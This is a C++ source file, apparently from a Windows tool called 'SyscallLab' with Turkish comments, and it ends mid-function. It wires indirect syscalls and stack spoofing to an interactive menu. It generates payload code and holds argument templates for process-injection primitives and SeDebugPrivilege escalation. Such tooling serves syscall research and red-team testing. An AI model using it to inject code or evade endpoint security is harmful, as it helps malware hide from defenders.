#include "Menu.hpp"
#include "SyscallResolver.hpp"
#include "IndirectSyscall.hpp"
#include "StackSpoofer.hpp"
#include "CETEnumSpoofer.hpp"
#include "ActionEngine.hpp"
#include "ApiCatalog.hpp"

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cctype>
#include <iostream>
#include <sstream>
#include <iomanip>
#include <algorithm>
#include <string>
#include <fstream>
#include <vector>

// ============================================================
// Eksik Yapılar / Sabitler
// ============================================================
typedef enum _PS_CREATE_STATE {
    PsCreateInitialState, PsCreateFailOnFileOpen, PsCreateFailOnSectionCreate,
    PsCreateFailExeFormat, PsCreateFailMachineMismatch, PsCreateFailExeName,
    PsCreateSuccess, PsCreateMaximumStates
} PS_CREATE_STATE;

typedef struct _PS_CREATE_INFO {
    SIZE_T Size; PS_CREATE_STATE State;
    union {
        struct { ULONG InitFlags; ULONG AdditionalFileAccess; } InitState;
        struct { NTSTATUS FailReason; } FailState;
        struct { PVOID OutputFlags; HANDLE FileHandle; HANDLE SectionHandle; } SuccessState;
    };
} PS_CREATE_INFO, *PPS_CREATE_INFO;

typedef struct _FILE_DISPOSITION_INFORMATION {
    BOOLEAN DeleteFile;
} FILE_DISPOSITION_INFORMATION, *PFILE_DISPOSITION_INFORMATION;

#ifndef FILE_DISPOSITION_INFORMATION_CLASS
#define FILE_DISPOSITION_INFORMATION_CLASS 13
#endif
#ifndef SE_DEBUG_PRIVILEGE
#define SE_DEBUG_PRIVILEGE 20L
#endif
#ifndef SE_SHUTDOWN_PRIVILEGE
#define SE_SHUTDOWN_PRIVILEGE 19L
#endif
#ifndef OBJ_CASE_INSENSITIVE
#define OBJ_CASE_INSENSITIVE 0x00000040L
#endif

namespace SyscallLab {

// ============================================================
// Yardımcılar
// ============================================================
static std::string trim(const std::string& s) {
    size_t a = s.find_first_not_of(" \t\r\n");
    if (a == std::string::npos) return "";
    size_t b = s.find_last_not_of(" \t\r\n");
    return s.substr(a, b - a + 1);
}

static std::string toLower(std::string s) {
    std::transform(s.begin(), s.end(), s.begin(),
        [](unsigned char c) { return (char)std::tolower(c); });
    return s;
}

static std::wstring ToWideUtf8(const std::string& s) {
    if (s.empty()) return L"";
    int len = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), nullptr, 0);
    if (len <= 0) return L"";
    std::wstring w(len, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), &w[0], len);
    return w;
}

static std::string ToUtf8(const std::wstring& w) {
    if (w.empty()) return "";
    int len = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    if (len <= 0) return "";
    std::string s(len, 0);
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &s[0], len, nullptr, nullptr);
    return s;
}

static bool ParseHexBytes(const std::string& hexs, std::vector<BYTE>& out) {
    std::string clean;
    for (char c : hexs) if (!std::isspace((unsigned char)c)) clean += c;
    if (clean.empty()) return false;
    if (clean.size() % 2) clean = "0" + clean;
    out.clear();
    for (size_t i = 0; i < clean.size(); i += 2) {
        if (!std::isxdigit((unsigned char)clean[i]) ||
            !std::isxdigit((unsigned char)clean[i+1])) return false;
        char buf[3] = { clean[i], clean[i+1], 0 };
        out.push_back((BYTE)std::strtoul(buf, nullptr, 16));
    }
    return true;
}

static std::string EscapeForCPP(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 8);
    for (unsigned char c : s) {
        switch (c) {
            case '\\': out += "\\\\"; break;
            case '"':  out += "\\\""; break;
            case '\n': out += "\\n";  break;
            case '\r': out += "\\r";  break;
            case '\t': out += "\\t";  break;
            case '\0': out += "\\0";  break;
            default:
                if (c < 0x20) { char h[8]; std::snprintf(h, sizeof(h), "\\x%02X", c); out += h; }
                else out += (char)c;
        }
    }
    return out;
}

static std::string EscapeForCPPW(const std::wstring& w) { return EscapeForCPP(ToUtf8(w)); }

static std::wstring BuildNtFilePath(const std::wstring& w) {
    if (w.empty()) return w;
    if (w.rfind(L"\\??\\",   0) == 0) return w;
    if (w.rfind(L"\\Device\\",0) == 0) return w;
    return L"\\??\\" + w;
}

static std::wstring BuildNtRegPath(const std::wstring& w) {
    if (w.empty()) return w;
    if (w.rfind(L"\\Registry\\", 0) == 0) return w;
    auto sub = [&](const wchar_t* prefix) -> std::wstring {
        size_t p = w.find(L'\\');
        std::wstring rest = (p != std::wstring::npos) ? w.substr(p + 1) : L"";
        return std::wstring(prefix) + rest;
    };
    if (w == L"HKLM" || w.rfind(L"HKLM\\", 0) == 0 || w.rfind(L"HKEY_LOCAL_MACHINE", 0) == 0)
        return sub(L"\\Registry\\Machine\\");
    if (w == L"HKCU" || w.rfind(L"HKCU\\", 0) == 0 || w.rfind(L"HKEY_CURRENT_USER", 0) == 0)
        return sub(L"\\Registry\\User\\");
    if (w.rfind(L"HKCR\\", 0) == 0 || w.rfind(L"HKEY_CLASSES_ROOT", 0) == 0)
        return sub(L"\\Registry\\Machine\\Software\\Classes\\");
    if (w.rfind(L"HKU\\", 0) == 0 || w.rfind(L"HKEY_USERS", 0) == 0)
        return sub(L"\\Registry\\User\\");
    return L"\\??\\" + w;
}

static std::wstring StripQuotes(const std::wstring& w) {
    if (w.size() >= 2 && w.front() == L'"' && w.back() == L'"') return w.substr(1, w.size() - 2);
    return w;
}
static std::string StripQuotes(const std::string& s) {
    if (s.size() >= 2 && s.front() == '"' && s.back() == '"') return s.substr(1, s.size() - 2);
    return s;
}

// ---- Sayısal ayıklama yardımcıları ----
static ULONG_PTR HexVal(const std::string& s, ULONG_PTR def = 0) {
    if (s.empty()) return def;
    std::string t = s;
    if (t.size() > 2 && t[0] == '0' && (t[1] == 'x' || t[1] == 'X')) t = t.substr(2);
    try { return (ULONG_PTR)std::strtoull(t.c_str(), nullptr, 16); }
    catch (...) { return def; }
}
static DWORD DecVal(const std::string& s, DWORD def = 0) {
    if (s.empty()) return def;
    try { return (DWORD)std::stoul(s); } catch (...) { return def; }
}
static SIZE_T SizeVal(const std::string& s, SIZE_T def = 0x1000) {
    if (s.empty()) return def;
    if (s.size() > 2 && s[0] == '0' && (s[1] == 'x' || s[1] == 'X'))
        return (SIZE_T)std::strtoull(s.c_str() + 2, nullptr, 16);
    return (SIZE_T)std::strtoull(s.c_str(), nullptr, 0);
}

// ---- Handle açma / kapatma / yetki (runtime) ----
static HANDLE OpenProcHandle(PVOID gadget, DWORD pid, ACCESS_MASK access, NTSTATUS* pst = nullptr) {
    if (pid == 0 || pid == (DWORD)-1) { if (pst) *pst = 0; return GetCurrentProcess(); }
    CLIENT_ID cid = { (HANDLE)(ULONG_PTR)pid, nullptr };
    OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, nullptr, 0, nullptr, nullptr);
    HANDLE h = nullptr;
    NTSTATUS st = IndirectSyscall::Invoke(
        SyscallResolver::Instance().Resolve("NtOpenProcess"), gadget, 4,
        (ULONG_PTR)&h, (ULONG_PTR)access, (ULONG_PTR)&oa, (ULONG_PTR)&cid);
    if (pst) *pst = st;
    return (st == 0) ? h : nullptr;
}
static HANDLE OpenThreadHandle(PVOID gadget, DWORD tid, ACCESS_MASK access, NTSTATUS* pst = nullptr) {
    CLIENT_ID cid = { nullptr, (HANDLE)(ULONG_PTR)tid };
    OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, nullptr, 0, nullptr, nullptr);
    HANDLE h = nullptr;
    NTSTATUS st = IndirectSyscall::Invoke(
        SyscallResolver::Instance().Resolve("NtOpenThread"), gadget, 4,
        (ULONG_PTR)&h, (ULONG_PTR)access, (ULONG_PTR)&oa, (ULONG_PTR)&cid);
    if (pst) *pst = st;
    return (st == 0) ? h : nullptr;
}
static void CloseNt(PVOID gadget, HANDLE h) {
    if (h && h != (HANDLE)-1 && h != GetCurrentProcess())
        IndirectSyscall::Invoke(SyscallResolver::Instance().Resolve("NtClose"), gadget, 1, (ULONG_PTR)h);
}
static void EnablePriv(PVOID gadget, ULONG luidValue) {
    HANDLE hToken = nullptr;
    NTSTATUS st = IndirectSyscall::Invoke(
        SyscallResolver::Instance().Resolve("NtOpenProcessToken"), gadget, 3,
        (ULONG_PTR)GetCurrentProcess(),
        (ULONG_PTR)(TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY),
        (ULONG_PTR)&hToken);
    if (st != 0 || !hToken) return;
    struct { ULONG PrivilegeCount; LUID_AND_ATTRIBUTES Privs[1]; } tp = {};
    tp.PrivilegeCount = 1;
    tp.Privs[0].Luid.LowPart  = luidValue;
    tp.Privs[0].Luid.HighPart = 0;
    tp.Privs[0].Attributes    = SE_PRIVILEGE_ENABLED;
    ULONG retLen = 0;
    IndirectSyscall::Invoke(SyscallResolver::Instance().Resolve("NtAdjustPrivilegesToken"),
        gadget, 6, (ULONG_PTR)hToken, FALSE, (ULONG_PTR)&tp,
        (ULONG_PTR)sizeof(tp), 0, (ULONG_PTR)&retLen);
    CloseNt(gadget, hToken);
}

// ============================================================
// EmitStandardArg — payload için argüman emit
// ============================================================
static void EmitStandardArg(std::ostream& out, const std::string& raw, size_t i, size_t j) {
    std::string var = "p" + std::to_string(i) + "_" + std::to_string(j);
    std::string buf = "b" + std::to_string(i) + "_" + std::to_string(j);
    std::string r   = trim(raw);
    std::string low = toLower(r);

    out << "    ULONG_PTR " << var << " = 0;\n";
    if (r.empty() || r == "0") return;

    if (low == "cur") {
        out << "    " << var << " = (ULONG_PTR)GetCurrentProcess();\n"; return;
    }
    if (low == "auto") {
        out << "    " << var << " = (ULONG_PTR)calloc(1, 256);\n"; return;
    }
    if (low.rfind("fill:", 0) == 0) {
        std::string num = trim(r.substr(5));
        out << "    { void* " << buf << " = calloc(1, 256); *(ULONG_PTR*)" << buf
            << " = (ULONG_PTR)(" << num << "); " << var << " = (ULONG_PTR)" << buf << "; }\n";
        return;
    }
    if (low.rfind("cid:", 0) == 0) {
        std::string num = trim(r.substr(4));
        out << "    { CLIENT_ID* " << buf << " = (CLIENT_ID*)calloc(1, sizeof(CLIENT_ID)); "
               "" << buf << "->UniqueProcess = (HANDLE)(ULONG_PTR)(" << num << "); "
               "" << buf << "->UniqueThread = nullptr; "
            << var << " = (ULONG_PTR)" << buf << "; }\n";
        return;
    }
    if (low.rfind("ctid:", 0) == 0) {
        std::string num = trim(r.substr(5));
        out << "    { CLIENT_ID* " << buf << " = (CLIENT_ID*)calloc(1, sizeof(CLIENT_ID)); "
               "" << buf << "->UniqueProcess = nullptr; "
               "" << buf << "->UniqueThread = (HANDLE)(ULONG_PTR)(" << num << "); "
            << var << " = (ULONG_PTR)" << buf << "; }\n";
        return;
    }
    if (low.rfind("hex:", 0) == 0) {
        std::vector<BYTE> bytes;
        if (!ParseHexBytes(r.substr(4), bytes) || bytes.empty()) {
            out << "    // [!] gecersiz hex, sifir birakildi\n"; return;
        }
        out << "    { static const unsigned char d[] = {";
        for (size_t k = 0; k < bytes.size(); ++k) {
            if (k) out << ",";
            char h[8]; std::snprintf(h, sizeof(h), "0x%02X", bytes[k]); out << h;
        }
        out << "}; void* " << buf << " = calloc(1, " << bytes.size()
            << "); memcpy(" << buf << ", d, " << bytes.size()
            << "); " << var << " = (ULONG_PTR)" << buf << "; }\n";
        return;
    }
    if (low.rfind("str:", 0) == 0 || low.rfind("ntpath:", 0) == 0) {
        bool isNt = (low.rfind("ntpath:", 0) == 0);
        std::string body = StripQuotes(r.substr(isNt ? 7 : 4));
        std::wstring w = ToWideUtf8(body);
        if (isNt) w = L"\\??\\" + w;
        std::string esc = EscapeForCPPW(w);
        out << "    { std::wstring ws = L\"" << esc << "\"; "
               "UNICODE_STRING* u = (UNICODE_STRING*)calloc(1, sizeof(UNICODE_STRING) + (ws.size()+1)*sizeof(wchar_t)); "
               "u->Buffer = (PWSTR)((BYTE*)u + sizeof(UNICODE_STRING)); "
               "u->Length = u->MaximumLength = (USHORT)(ws.size()*sizeof(wchar_t)); "
               "memcpy(u->Buffer, ws.c_str(), u->Length); "
            << var << " = (ULONG_PTR)u; }\n";
        return;
    }
    if (low.rfind("obj:", 0) == 0) {
        std::string body = StripQuotes(r.substr(4));
        std::wstring w  = ToWideUtf8(body);
        std::wstring nt = BuildNtRegPath(w);
        std::string esc = EscapeForCPPW(nt);
        out << "    { std::wstring ws = L\"" << esc << "\"; "
               "UNICODE_STRING* u = (UNICODE_STRING*)calloc(1, sizeof(UNICODE_STRING) + (ws.size()+1)*sizeof(wchar_t)); "
               "u->Buffer = (PWSTR)((BYTE*)u + sizeof(UNICODE_STRING)); "
               "u->Length = u->MaximumLength = (USHORT)(ws.size()*sizeof(wchar_t)); "
               "memcpy(u->Buffer, ws.c_str(), u->Length); "
               "OBJECT_ATTRIBUTES* oa = (OBJECT_ATTRIBUTES*)calloc(1, sizeof(OBJECT_ATTRIBUTES)); "
               "oa->Length = sizeof(OBJECT_ATTRIBUTES); oa->ObjectName = u; "
               "oa->Attributes = OBJ_CASE_INSENSITIVE; oa->RootDirectory = nullptr; "
            << var << " = (ULONG_PTR)oa; }\n";
        return;
    }
    if (low.rfind("arr:", 0) == 0) {
        std::string list = r.substr(4);
        std::vector<std::string> items;
        std::stringstream ss(list); std::string tok;
        while (std::getline(ss, tok, ',')) items.push_back(trim(tok));
        if (items.empty()) return;
        out << "    { static ULONG_PTR arr[] = {";
        for (size_t k = 0; k < items.size(); ++k) {
            if (k) out << ",";
            out << "(" << items[k] << ")";
        }
        out << "}; void* " << buf << " = calloc(1, sizeof(arr)); "
               "memcpy(" << buf << ", arr, sizeof(arr)); "
            << var << " = (ULONG_PTR)" << buf << "; }\n";
        return;
    }

    out << "    " << var << " = (ULONG_PTR)(" << r << ");\n";
}

// ============================================================
// Constructor / Destructor
// ============================================================
Menu::Menu() { BuildKnownTemplates(); }
Menu::~Menu() {
    for (PVOID b : m_sessionBuffers) std::free(b);
    m_sessionBuffers.clear();
}

void Menu::FreeQueuedEntry(QueuedEntry& e) {
    for (PVOID b : e.allocations) {
        auto it = std::find(m_sessionBuffers.begin(), m_sessionBuffers.end(), b);
        if (it != m_sessionBuffers.end()) m_sessionBuffers.erase(it);
        std::free(b);
    }
    e.allocations.clear();
}

void Menu::AddToQueue(const std::string& apiName, DWORD ssn,
                      const std::vector<ULONG_PTR>& params,
                      const std::vector<std::string>& rawInputs) {
    QueuedEntry entry;
    entry.call.apiName = apiName;
    entry.call.ssn = ssn;
    entry.call.params = params;
    entry.call.rawInputs = rawInputs;
    entry.call.note = "From ActionEngine";

    while (entry.call.params.size() < 11) entry.call.params.push_back(0);
    size_t need = (std::max)(entry.call.params.size(), entry.call.rawInputs.size());
    while (entry.call.parsedDesc.size() < need) entry.call.parsedDesc.push_back("0");

    m_queue.push_back(std::move(entry));
}

void Menu::BuildKnownTemplates() {
    m_apis = {
    { "NtAllocateVirtualMemory", {
        {"ProcessHandle","cur"}, {"&BaseAddress","auto"}, {"ZeroBits","0"},
        {"&RegionSize","fill:0x1000"}, {"AllocationType","0x3000"}, {"Protect","0x04"},
    }, true },
    { "NtFreeVirtualMemory", {
        {"ProcessHandle","cur"}, {"&BaseAddress","fill:0x..."},
        {"&RegionSize","fill:0x1000"}, {"FreeType","0x8000"},
    }, true },
    { "NtProtectVirtualMemory", {
        {"ProcessHandle","cur"}, {"&BaseAddress","fill:0x..."},
        {"&RegionSize","fill:0x1000"}, {"NewProtect","0x20"}, {"&OldProtect","auto"},
    }, true },
    { "NtReadVirtualMemory", {
        {"ProcessHandle","cur"}, {"BaseAddress","fill:0x..."},
        {"Buffer","auto"}, {"BufferSize","8"}, {"&BytesRead","auto"},
    }, true },
    { "NtWriteVirtualMemory", {
        {"ProcessHandle","cur"}, {"BaseAddress","fill:0x..."},
        {"Buffer","fill:0x41414141"}, {"BufferSize","8"}, {"&BytesWritten","auto"},
    }, true },
    { "NtQueryVirtualMemory", {
        {"ProcessHandle","cur"}, {"BaseAddress","fill:0x..."},
        {"MemoryInfoClass","0"}, {"&MemoryInfo","auto"},
        {"MemoryInfoLen","fill:0x30"}, {"&ReturnLength","auto"},
    }, true },
    // DÜZELTİLDİ: cid: kullan (fill yerine)
    { "NtOpenProcess", {
        {"&ProcessHandle","auto"}, {"DesiredAccess","0x1FFFFF"},
        {"&ObjectAttrs","0"}, {"&ClientId","cid:<pid>"},
    }, true },
    { "NtTerminateProcess", { {"ProcessHandle","0x..."}, {"ExitStatus","0"} }, true },
    { "NtSuspendProcess", { {"ProcessHandle","0x..."} }, true },
    { "NtResumeProcess",  { {"ProcessHandle","0x..."} }, true },
    { "NtQueryInformationProcess", {
        {"ProcessHandle","0x..."}, {"ProcessInfoClass","0"}, {"&ProcessInfo","auto"},
        {"ProcessInfoLen","fill:0x30"}, {"&ReturnLength","auto"},
    }, true },
    { "NtCreateThreadEx", {
        {"&ThreadHandle","auto"}, {"DesiredAccess","0x1FFFFF"}, {"&ObjectAttrs","0"},
        {"ProcessHandle","0x..."}, {"StartRoutine","0x<addr>"}, {"Argument","0"},
        {"CreateFlags","0"}, {"ZeroBits","0"}, {"StackSize","0"},
        {"MaxStackSize","0"}, {"&AttributeList","0"},
    }, true },
    // DÜZELTİLDİ: ctid: kullan
    { "NtOpenThread", {
        {"&ThreadHandle","auto"}, {"DesiredAccess","0x1FFFFF"},
        {"&ObjectAttrs","0"}, {"&ClientId","ctid:<tid>"},
    }, true },
    { "NtTerminateThread", { {"ThreadHandle","0x..."}, {"ExitStatus","0"} }, true },
    { "NtSuspendThread", { {"ThreadHandle","0x..."}, {"&PreviousCount","auto"} }, true },
    { "NtResumeThread",  { {"ThreadHandle","0x..."}, {"&PreviousCount","auto"} }, true },
    { "NtQueryInformationThread", {
        {"ThreadHandle","0x..."}, {"ThreadInfoClass","0"}, {"&ThreadInfo","auto"},
        {"ThreadInfoLen","fill:0x30"}, {"&ReturnLength","auto"},
    }, true },
    { "NtDelayExecution", { {"Alertable","0"}, {"&Interval","fill:0xE8030000"} }, true },
    { "NtCreateFile", {
        {"&FileHandle","auto"}, {"DesiredAccess","0x40000000"},
        {"&ObjectAttributes","obj:\"C:\\\\test.txt\""},
        {"&IoStatusBlock","auto"}, {"AllocationSize","0"},
        {"FileAttributes","0x80"}, {"ShareAccess","0x3"},
        {"CreateDisposition","0x5"}, {"CreateOptions","0x40"},
        {"EaBuffer","0"}, {"EaLength","0"},
    }, true },
    { "NtReadFile", {
        {"FileHandle","0x..."}, {"Event","0"}, {"ApcRoutine","0"},
        {"ApcContext","0"}, {"&IoStatusBlock","auto"},
        {"Buffer","auto"}, {"Length","fill:0x100"}, {"&ByteOffset","0"}, {"Key","0"},
    }, true },
    { "NtWriteFile", {
        {"FileHandle","0x..."}, {"Event","0"}, {"ApcRoutine","0"},
        {"ApcContext","0"}, {"&IoStatusBlock","auto"},
        {"Buffer","hex:48656C6C6F0A"}, {"Length","fill:0x6"}, {"&ByteOffset","0"}, {"Key","0"},
    }, true },
    { "NtDeleteFile", { {"&ObjectAttributes","obj:\"C:\\\\test.txt\""} }, true },
    { "NtQueryInformationFile", {
        {"FileHandle","0x..."}, {"&IoStatusBlock","auto"},
        {"&FileInformation","auto"}, {"Length","fill:0x30"},
        {"FileInformationClass","5"},
    }, true },
    { "NtSetInformationFile", {
        {"FileHandle","0x..."}, {"&IoStatusBlock","auto"},
        {"FileInformation","hex:0100000000000000"}, {"Length","fill:0x1"},
        {"FileInformationClass","13"},
    }, true },
    { "NtOpenKey", {
        {"&KeyHandle","auto"}, {"DesiredAccess","0x20019"},
        {"&ObjectAttributes","obj:\"HKLM\\\\Software\\\\Test\""},
    }, true },
    { "NtCreateKey", {
        {"&KeyHandle","auto"}, {"DesiredAccess","0x2001F"},
        {"&ObjectAttributes","obj:\"HKLM\\\\Software\\\\Test\""},
        {"TitleIndex","0"}, {"Class","0"}, {"&Disposition","auto"}, {"CreateOptions","0"},
    }, true },
    { "NtSetValueKey", {
        {"KeyHandle","0x..."}, {"&ValueName","str:\"MyValue\""},
        {"TitleIndex","0"}, {"Type","1"}, {"Data","hex:414243"}, {"DataSize","fill:0x3"},
    }, true },
    { "NtQueryValueKey", {
        {"KeyHandle","0x..."}, {"&ValueName","str:\"MyValue\""},
        {"KeyValueInformationClass","1"}, {"&KeyValueInformation","auto"},
        {"Length","fill:0x400"}, {"&ResultLength","auto"},
    }, true },
    { "NtDeleteKey", { {"KeyHandle","0x..."} }, true },
    { "NtDeleteValueKey", {
        {"KeyHandle","0x..."}, {"&ValueName","str:\"MyValue\""},
    }, true },
    { "NtCreateEvent", {
        {"&EventHandle","auto"}, {"DesiredAccess","0x1F0003"},
        {"&ObjectAttributes","0"}, {"EventType","1"}, {"InitialState","0"},
    }, true },
    { "NtSetEvent", { {"EventHandle","0x..."}, {"&PreviousState","auto"} }, true },
    { "NtWaitForSingleObject", {
        {"Handle","0x..."}, {"Alertable","0"}, {"&Timeout","fill:0x10270000"},
    }, true },
    { "NtCreateMutant", {
        {"&MutantHandle","auto"}, {"DesiredAccess","0x1F0001"},
        {"&ObjectAttributes","0"}, {"InitialOwner","0"},
    }, true },
    { "NtReleaseMutant", { {"MutantHandle","0x..."}, {"&PreviousCount","auto"} }, true },
    { "NtOpenProcessToken", {
        {"ProcessHandle","cur"}, {"DesiredAccess","0x8"}, {"&TokenHandle","auto"},
    }, true },
    { "NtAdjustPrivilegesToken", {
        {"TokenHandle","0x..."}, {"DisableAllPrivileges","0"},
        {"NewState","hex:0100000000000000"}, {"BufferLength","fill:0x0"},
        {"PreviousState","0"}, {"&ReturnLength","auto"},
    }, true },
    { "NtQueryInformationToken", {
        {"TokenHandle","0x..."}, {"TokenInformationClass","1"},
        {"&TokenInformation","auto"}, {"TokenInformationLength","fill:0x100"},
        {"&ReturnLength","auto"},
    }, true },
    { "NtClose", { {"Handle","0x..."} }, true },
    { "NtDuplicateObject", {
        {"SourceProcessHandle","cur"}, {"SourceHandle","0x..."},
        {"TargetProcessHandle","cur"}, {"&TargetHandle","auto"},
        {"DesiredAccess","0"}, {"HandleAttributes","0"}, {"Options","0"},
    }, true },
    { "NtQueryObject", {
        {"Handle","0x..."}, {"ObjectInformationClass","0"},
        {"&ObjectInformation","auto"}, {"ObjectInformationLength","fill:0x100"},
        {"&ReturnLength","auto"},
    }, true },
    { "NtQuerySystemInformation", {
        {"SystemInfoClass","5"}, {"&SystemInfo","auto"},
        {"SystemInfoLen","fill:0x10000"}, {"&ReturnLength","auto"},
    }, true },
    { "NtQuerySystemTime", { {"&SystemTime","auto"} }, true },
    };

    // ---- Genis Nt*/Zw* kataloğu (~420) ----
    Menu_PopulateFullCatalog(m_apis);
    // ---- Referans-only Rtl*/Win32 kataloğu (~520) ----
    Menu_PopulateReferenceCatalog(m_apis);
}

ULONG_PTR Menu::ParseValue(const std::string& input,
                            std::vector<PVOID>& allocations,
                            std::string& desc)
{
    std::string s = trim(input);
    desc = "0";
    if (s.empty() || s == "0") return 0;
    std::string low = toLower(s);

    if (low == "cur") { desc = "cur"; return reinterpret_cast<ULONG_PTR>(GetCurrentProcess()); }

    if (low == "auto") {
        PVOID buf = std::calloc(1, 256);
        if (!buf) return 0;
        allocations.push_back(buf); m_sessionBuffers.push_back(buf);
        desc = "auto"; return reinterpret_cast<ULONG_PTR>(buf);
    }

    if (low.rfind("fill:", 0) == 0) {
        ULONG_PTR v = std::strtoull(s.c_str() + 5, nullptr, 0);
        PVOID buf = std::calloc(1, 256);
        if (!buf) return 0;
        *reinterpret_cast<ULONG_PTR*>(buf) = v;
        allocations.push_back(buf); m_sessionBuffers.push_back(buf);
        char d[64]; std::snprintf(d, sizeof(d), "fill:0x%llX", (unsigned long long)v); desc = d;
        return reinterpret_cast<ULONG_PTR>(buf);
    }

    // YENİ: cid:<pid> — CLIENT_ID yapısı (UniqueProcess)
    if (low.rfind("cid:", 0) == 0) {
        ULONG_PTR pidVal = std::strtoull(s.c_str() + 4, nullptr, 0);
        PVOID buf = std::calloc(1, sizeof(CLIENT_ID));
        if (!buf) return 0;
        CLIENT_ID* cid = reinterpret_cast<CLIENT_ID*>(buf);
        cid->UniqueProcess = (HANDLE)(ULONG_PTR)pidVal;
        cid->UniqueThread  = nullptr;
        allocations.push_back(buf); m_sessionBuffers.push_back(buf);
        char d[64]; std::snprintf(d, sizeof(d), "cid(pid=0x%llX)", (unsigned long long)pidVal); desc = d;
        return reinterpret_cast<ULONG_PTR>(buf);
    }
    // YENİ: ctid:<tid> — CLIENT_ID yapısı (UniqueThread)
    if (low.rfind("ctid:", 0) == 0) {
        ULONG_PTR tidVal = std::strtoull(s.c_str() + 5, nullptr, 0);
        PVOID buf = std::calloc(1, sizeof(CLIENT_ID));
        if (!buf) return 0;
        CLIENT_ID* cid = reinterpret_cast<CLIENT_ID*>(buf);
        cid->UniqueProcess = nullptr;
        cid->UniqueThread  = (HANDLE)(ULONG_PTR)tidVal;
        allocations.push_back(buf); m_sessionBuffers.push_back(buf);
        char d[64]; std::snprintf(d, sizeof(d), "ctid(tid=0x%llX)", (unsigned long long)tidVal); desc = d;
        return reinterpret_cast<ULONG_PTR>(buf);
    }

    if (low.rfind("hex:", 0) == 0) {
        std::vector<BYTE> bytes;
        if (!ParseHexBytes(s.substr(4), bytes)) { desc = "hex: INVALID"; return 0; }
        SIZE_T sz = bytes.size();
        PVOID buf = std::calloc(1, sz ? sz : 1);
        if (!buf) return 0;
        if (sz) std::memcpy(buf, bytes.data(), sz);
        allocations.push_back(buf); m_sessionBuffers.push_back(buf);
        char d[64]; std::snprintf(d, sizeof(d), "hex (%zu bytes)", sz); desc = d;
        return reinterpret_cast<ULONG_PTR>(buf);
    }

    if (low.rfind("arr:", 0) == 0) {
        std::string list = s.substr(4);
        std::vector<ULONG_PTR> items;
        std::stringstream ss(list); std::string tok;
        while (std::getline(ss, tok, ','))
            items.push_back(std::strtoull(trim(tok).c_str(), nullptr, 0));
        SIZE_T sz = items.size() * sizeof(ULONG_PTR);
        PVOID buf = std::calloc(1, sz ? sz : 1);
        if (!buf) return 0;
        if (sz) std::memcpy(buf, items.data(), sz);
        allocations.push_back(buf); m_sessionBuffers.push_back(buf);
        char d[64]; std::snprintf(d, sizeof(d), "arr (%zu items)", items.size()); desc = d;
        return reinterpret_cast<ULONG_PTR>(buf);
    }

    if (low.rfind("str:", 0) == 0) {
        std::string raw = StripQuotes(s.substr(4));
        std::wstring w = ToWideUtf8(raw);
        USHORT byteLen = (USHORT)(w.size() * sizeof(wchar_t));
        SIZE_T total = sizeof(UNICODE_STRING) + byteLen + sizeof(wchar_t);
        PVOID buf = std::calloc(1, total);
        if (!buf) return 0;
        UNICODE_STRING* us = reinterpret_cast<UNICODE_STRING*>(buf);
        us->Buffer = reinterpret_cast<PWSTR>(reinterpret_cast<BYTE*>(buf) + sizeof(UNICODE_STRING));
        us->Length = byteLen; us->MaximumLength = byteLen + (USHORT)sizeof(wchar_t);
        if (byteLen) std::memcpy(us->Buffer, w.c_str(), byteLen);
        allocations.push_back(buf); m_sessionBuffers.push_back(buf);
        desc = "str:" + raw; return reinterpret_cast<ULONG_PTR>(buf);
    }

    if (low.rfind("ntpath:", 0) == 0) {
        std::string raw = StripQuotes(s.substr(7));
        std::wstring w = L"\\??\\" + ToWideUtf8(raw);
        USHORT byteLen = (USHORT)(w.size() * sizeof(wchar_t));
        SIZE_T total = sizeof(UNICODE_STRING) + byteLen + sizeof(wchar_t);
        PVOID buf = std::calloc(1, total);
        if (!buf) return 0;
        UNICODE_STRING* us = reinterpret_cast<UNICODE_STRING*>(buf);
        us->Buffer = reinterpret_cast<PWSTR>(reinterpret_cast<BYTE*>(buf) + sizeof(UNICODE_STRING));
        us->Length = byteLen; us->MaximumLength = byteLen + (USHORT)sizeof(wchar_t);
        if (byteLen) std::memcpy(us->Buffer, w.c_str(), byteLen);
        allocations.push_back(buf); m_sessionBuffers.push_back(buf);
        desc = "ntpath:" + raw; return reinterpret_cast<ULONG_PTR>(buf);
    }

    if (low.rfind("obj:", 0) == 0) {
        std::string raw = StripQuotes(s.substr(4));
        std::wstring w = ToWideUtf8(raw);
        std::wstring nt = BuildNtRegPath(w);
        bool isReg = (nt.rfind(L"\\Registry\\", 0) == 0);

        USHORT byteLen = (USHORT)(nt.size() * sizeof(wchar_t));
        SIZE_T usTotal = sizeof(UNICODE_STRING) + byteLen + sizeof(wchar_t);
        PVOID usBuf = std::calloc(1, usTotal);
        if (!usBuf) return 0;
        UNICODE_STRING* us = reinterpret_cast<UNICODE_STRING*>(usBuf);
        us->Buffer = reinterpret_cast<PWSTR>(reinterpret_cast<BYTE*>(usBuf) + sizeof(UNICODE_STRING));
        us->Length = byteLen; us->MaximumLength = byteLen + (USHORT)sizeof(wchar_t);
        if (byteLen) std::memcpy(us->Buffer, nt.c_str(), byteLen);
        allocations.push_back(usBuf); m_sessionBuffers.push_back(usBuf);

        PVOID oaBuf = std::calloc(1, sizeof(OBJECT_ATTRIBUTES));
        if (!oaBuf) return 0;
        OBJECT_ATTRIBUTES* oa = reinterpret_cast<OBJECT_ATTRIBUTES*>(oaBuf);
        oa->Length = sizeof(OBJECT_ATTRIBUTES);
        oa->ObjectName = us; oa->Attributes = OBJ_CASE_INSENSITIVE; oa->RootDirectory = nullptr;
        allocations.push_back(oaBuf); m_sessionBuffers.push_back(oaBuf);
        desc = isReg ? ("obj(reg):" + raw) : ("obj:" + raw);
        return reinterpret_cast<ULONG_PTR>(oaBuf);
    }

    ULONG_PTR v = std::strtoull(s.c_str(), nullptr, 0);
    char d[64]; std::snprintf(d, sizeof(d), "0x%llX", (unsigned long long)v); desc = d;
    return v;
}

std::string Menu::ReadLine(const char* prompt) {
    std::cout << prompt;
    std::string line; std::getline(std::cin, line);
    return trim(line);
}

void Menu::ShowHeader(const char* title) {
